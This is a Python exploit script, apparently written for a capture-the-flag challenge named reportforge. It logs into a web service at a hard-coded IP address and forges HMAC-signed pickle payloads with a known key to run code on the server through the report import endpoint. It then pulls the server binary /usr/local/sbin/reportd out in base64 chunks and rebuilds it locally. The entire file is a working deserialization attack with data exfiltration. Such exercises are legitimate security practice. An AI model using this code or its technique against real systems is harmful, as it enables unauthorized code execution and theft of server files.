#!/usr/bin/env python3
"""Exfiltrate /usr/local/sbin/reportd in chunks (readable by www-data) and rebuild it."""
import subprocess, os, pickle, base64, hmac, hashlib, re, time

B = "http://3.111.13.29:42735"
J = "/tmp/rfC.jar"
KEY = b"c8e1f4a29b7d6035a2e9b7d6c1f4a8e3d9c2f7a4e1b8d6035c2a9e7f4b1d60358"
CHUNK = 3000

def sh(args, out=None):
    cmd = ["curl", "-s", "-m", "60", "-b", J, "-c", J] + args
    if out:
        cmd += ["-o", out, "-w", "%{http_code}"]
    return subprocess.run(cmd, capture_output=True).stdout.decode(errors="replace").strip()

def payload(expr, path):
    class E:
        def __reduce__(self):
            return (eval, (expr,))
    raw = pickle.dumps(E())
    sig = hmac.new(KEY, raw, hashlib.sha256).hexdigest()
    open(path + ".bin", "wb").write((sig + "." + base64.b64encode(raw).decode()).encode())
    return path + ".bin"

if os.path.exists(J):
    os.unlink(J)
sh(["-X", "POST", "-d", "username=zzA&password=zzA", f"{B}/login"], "/tmp/Cl")

# discover size
expr0 = ("{'title':'sz','body':str(__import__('os').path.getsize('/usr/local/sbin/reportd')),'tags':''}")
sh(["-X", "POST", "-F", f"backup=@{payload(expr0,'/tmp/wC0')}", f"{B}/report/import"], "/tmp/C0")
sh([f"{B}/"], "/tmp/Cd")
d = open("/tmp/Cd", "rb").read().decode("utf-8", "replace")
rid = re.findall(r'href="/report/(\d+)"', d)[0]
sh([f"{B}/report/{rid}"], "/tmp/Cr")
h = open("/tmp/Cr", "rb").read().decode("utf-8", "replace")
i = h.find('pre-wrap;">'); j = h.find('</div>', i)
size = int(h[i+11:j].strip())
print("size:", size)

n = (size + CHUNK - 1) // CHUNK
print("chunks:", n)
for k in range(n):
    expr = ("{'title':'c%d','body':__import__('base64').b64encode(__import__('builtins').open('/usr/local/sbin/reportd','rb').read()[%d:%d]).decode(),'tags':''}"
            % (k, k*CHUNK, (k+1)*CHUNK))
    sh(["-X", "POST", "-F", f"backup=@{payload(expr, '/tmp/wc%d' % k)}", f"{B}/report/import"], "/tmp/Ci%d" % k)

sh([f"{B}/"], "/tmp/Cd2")
d = open("/tmp/Cd2", "rb").read().decode("utf-8", "replace")
allids = re.findall(r'href="/report/(\d+)"[^>]*>\s*c(\d+)', d)
print("ids:", allids[:10])
blobs = {}
for rid_, k in allids:
    sh([f"{B}/report/{rid_}"], f"/tmp/Cr_{k}")
    hh = open(f"/tmp/Cr_{k}", "rb").read().decode("utf-8", "replace")
    i = hh.find('pre-wrap;">'); j = hh.find('</div>', i)
    b64 = ''.join(c for c in hh[i+11:j] if c.isalnum() or c in '+/=')
    blobs[int(k)] = base64.b64decode(b64 + '=' * (-len(b64) % 4))
data = b''.join(blobs[k] for k in sorted(blobs))
open("/mnt/c/Users/Professional/Documents/MultiTool/HomeChats/Chat-94/ctf/reportforge/reportd_full.bin", "wb").write(data)
print("rebuilt", len(data))
